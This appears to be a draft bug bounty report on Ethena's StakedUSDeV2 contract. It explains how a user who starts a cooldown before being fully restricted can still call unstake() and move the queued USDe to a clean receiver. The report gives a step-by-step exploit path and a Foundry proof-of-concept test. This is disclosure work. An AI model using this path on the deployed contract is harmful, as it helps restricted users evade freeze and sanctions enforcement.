Use asset:

  - https://etherscan.io/address/0x9d39A5DE30E57443Bff2A8307A4256C8797A3497

  Use impact:

  - Medium: Griefing (e.g. no profit motive for an attacker, but damage to the users or the protocol)

  Below is a submission-ready draft.

  ## 1. Title

  Missing restriction check in StakedUSDeV2.unstake() allows post-cooldown full-restricted users to bypass freeze enforcement and withdraw to a clean receiver, leading to griefing

  ## 2. Description

  ### Brief/Intro

  StakedUSDeV2 enforces FULL_RESTRICTED_STAKER_ROLE only when a cooldown is initiated, not when cooled funds are later claimed from USDeSilo. As a result, a user can start cooldown before being fully restricted, wait
  until restriction is applied, and still successfully call unstake(cleanReceiver) after cooldown expiry. This defeats Ethena’s intended freeze/restriction enforcement for funds already moved into the silo and allows
  a restricted user to extract those assets to an arbitrary clean receiver.

  ### Vulnerability Details

  The vulnerability is caused by a mismatch between:

  - restriction enforcement at cooldown-initiation time
  - no restriction enforcement at cooldown-claim time

  #### 1. Restriction is enforced only during cooldown initiation

  When a user calls cooldownAssets() or cooldownShares(), StakedUSDeV2 ultimately calls _withdraw(...) from StakedUSDe, which blocks any caller / owner / receiver with FULL_RESTRICTED_STAKER_ROLE:

  function _withdraw(address caller, address receiver, address _owner, uint256 assets, uint256 shares)
    internal
    override
    nonReentrant
    notZero(assets)
    notZero(shares)
  {
    if (
      hasRole(FULL_RESTRICTED_STAKER_ROLE, caller) || hasRole(FULL_RESTRICTED_STAKER_ROLE, receiver)
        || hasRole(FULL_RESTRICTED_STAKER_ROLE, _owner)
    ) {
      revert OperationNotAllowed();
    }

    super._withdraw(caller, receiver, _owner, assets, shares);
    _checkMinShares();
  }

  This means a fully restricted user cannot start a cooldown.

  #### 2. But restriction is not enforced during claim from the silo

  After cooldown has already been started, StakedUSDeV2.unstake() contains no role checks at all:

  function unstake(address receiver) external {
    UserCooldown storage userCooldown = cooldowns[msg.sender];
    uint256 assets = userCooldown.underlyingAmount;

    if (block.timestamp >= userCooldown.cooldownEnd || cooldownDuration == 0) {
      userCooldown.cooldownEnd = 0;
      userCooldown.underlyingAmount = 0;

      silo.withdraw(receiver, assets);
    } else {
      revert InvalidCooldown();
    }
  }

  USDeSilo.withdraw() also performs no restriction enforcement. It only checks that the caller is the staking vault:

  function withdraw(address to, uint256 amount) external onlyStakingVault {
    _USDE.transfer(to, amount);
  }

  #### 3. Shares are already gone once cooldown starts

  During cooldown initiation, the user’s shares are burned and the underlying USDe is moved into the silo. That means the admin confiscation path in redistributeLockedAmount() no longer has any sUSDe balance to seize:

  function redistributeLockedAmount(address from, address to) external nonReentrant onlyRole(DEFAULT_ADMIN_ROLE) {
    if (hasRole(FULL_RESTRICTED_STAKER_ROLE, from) && !hasRole(FULL_RESTRICTED_STAKER_ROLE, to)) {
      uint256 amountToDistribute = balanceOf(from);
      uint256 usdeToVest = previewRedeem(amountToDistribute);
      _burn(from, amountToDistribute);
      ...
    } else {
      revert OperationNotAllowed();
    }
  }

  If balanceOf(from) == 0 because cooldown has already burned the shares, the admin cannot recover the silo-held funds via this function.

  #### 4. End-to-end exploit path

  A restricted user can therefore do the following:

  1. Deposit USDe into StakedUSDeV2
  2. Call cooldownAssets() or cooldownShares() before being restricted
  3. Shares are burned and USDe is moved into USDeSilo
  4. Admin later grants FULL_RESTRICTED_STAKER_ROLE
  5. Admin can no longer seize those silo-held funds via redistributeLockedAmount()
  6. After cooldown expiry, the user calls unstake(cleanReceiver)
  7. The full queued USDe is transferred to the clean receiver despite the user now being fully restricted

  This is not hypothetical. I added and executed a local Foundry PoC proving the exact sequence succeeds.

  ### Impact Details

  The correct in-scope impact is:

  - Medium: Griefing (e.g. no profit motive for an attacker, but damage to the users or the protocol)

  Why this impact fits:

  - this is not simple UX degradation or delayed returns
  - this is a bypass of Ethena’s intended full-restriction / freeze enforcement
  - the bug allows a fully restricted account to still extract silo-held USDe to a clean address
  - this damages the protocol’s sanctions / compliance / enforcement guarantees for already-cooled positions

  What this is not:

  - not cross-user theft
  - not permanent freezing
  - not protocol insolvency
  - not a mere “returns differ slightly” issue

  The practical loss is that funds the protocol expects to keep effectively frozen after restriction can still be withdrawn if the user started cooldown before the restriction was applied. The entire silo-held amount
  for that user is recoverable in this way.

  ### References

  - Scoped asset:
      - https://etherscan.io/address/0x9d39A5DE30E57443Bff2A8307A4256C8797A3497
  - Ethena scope page:
      - https://immunefi.com/bug-bounty/ethena/scope/#assets
  - Relevant code:
      - contracts/contracts/StakedUSDeV2.sol
      - contracts/contracts/StakedUSDe.sol
      - contracts/contracts/USDeSilo.sol
  - Verified local PoC test added to:
      - contracts/test/foundry/staking/StakedUSDeV2.blacklist.t.sol

  ## 3. Proof of Concept

  ## Proof of Concept

  I added the following test to contracts/test/foundry/staking/StakedUSDeV2.blacklist.t.sol and executed it successfully:

  - test_fullBlacklist_afterCooldownStart_canStillClaimViaSiloToCleanReceiver

  It passes and proves the issue.

  ### Test logic

  function test_fullBlacklist_afterCooldownStart_canStillClaimViaSiloToCleanReceiver() public {
    _mintApproveDeposit(alice, _amount, false);

    vm.startPrank(alice);
    stakedUSDe.cooldownAssets(_amount);
    (uint104 cooldownEnd, uint256 assetsOut) = stakedUSDe.cooldowns(alice);
    vm.stopPrank();

    assertEq(stakedUSDe.balanceOf(alice), 0, "shares should be burned at cooldown start");
    assertEq(usdeToken.balanceOf(address(stakedUSDe)), 0, "vault should no longer hold queued assets");
    assertEq(usdeToken.balanceOf(address(stakedUSDe.silo())), assetsOut, "silo should hold queued assets");

    vm.startPrank(owner);
    stakedUSDe.grantRole(FULL_RESTRICTED_STAKER_ROLE, alice);
    vm.stopPrank();

    assertTrue(stakedUSDe.hasRole(FULL_RESTRICTED_STAKER_ROLE, alice), "alice should now be fully restricted");

    vm.startPrank(owner);
    stakedUSDe.redistributeLockedAmount(alice, bob);
    vm.stopPrank();

    assertEq(stakedUSDe.balanceOf(alice), 0, "no shares remain for admin redistribution");
    assertEq(stakedUSDe.balanceOf(bob), 0, "redistribution should not seize silo-held funds");
    assertEq(usdeToken.balanceOf(address(stakedUSDe.silo())), assetsOut, "silo-held assets remain queued");

    vm.warp(cooldownEnd + 1);

    uint256 bobBalanceBefore = usdeToken.balanceOf(bob);
    vm.prank(alice);
    stakedUSDe.unstake(bob);
    uint256 bobBalanceAfter = usdeToken.balanceOf(bob);

    assertApproxEqAbs(bobBalanceAfter - bobBalanceBefore, assetsOut, 1, "clean receiver should receive queued USDe");
    assertEq(usdeToken.balanceOf(address(stakedUSDe.silo())), 0, "silo should be drained after claim");

    (uint104 cooldownEndAfter, uint256 assetsAfter) = stakedUSDe.cooldowns(alice);
    assertEq(cooldownEndAfter, 0, "cooldown end should be cleared");
    assertEq(assetsAfter, 0, "queued assets should be cleared");
  }

  ### What the PoC proves

  The PoC proves all of the following:

  1. A user can queue funds into USDeSilo before being restricted
  2. Starting cooldown burns the user’s sUSDe shares
  3. After that point, redistributeLockedAmount() cannot seize the silo-held funds because there are no shares left to burn or redirect
  4. A later grant of FULL_RESTRICTED_STAKER_ROLE does not block unstake()
  5. The fully restricted user can still withdraw the queued USDe to an arbitrary clean receiver

  ### Command used

  forge test --match-test test_fullBlacklist_afterCooldownStart_canStillClaimViaSiloToCleanReceiver

  ### Result

  The test passes, confirming the vulnerability is real.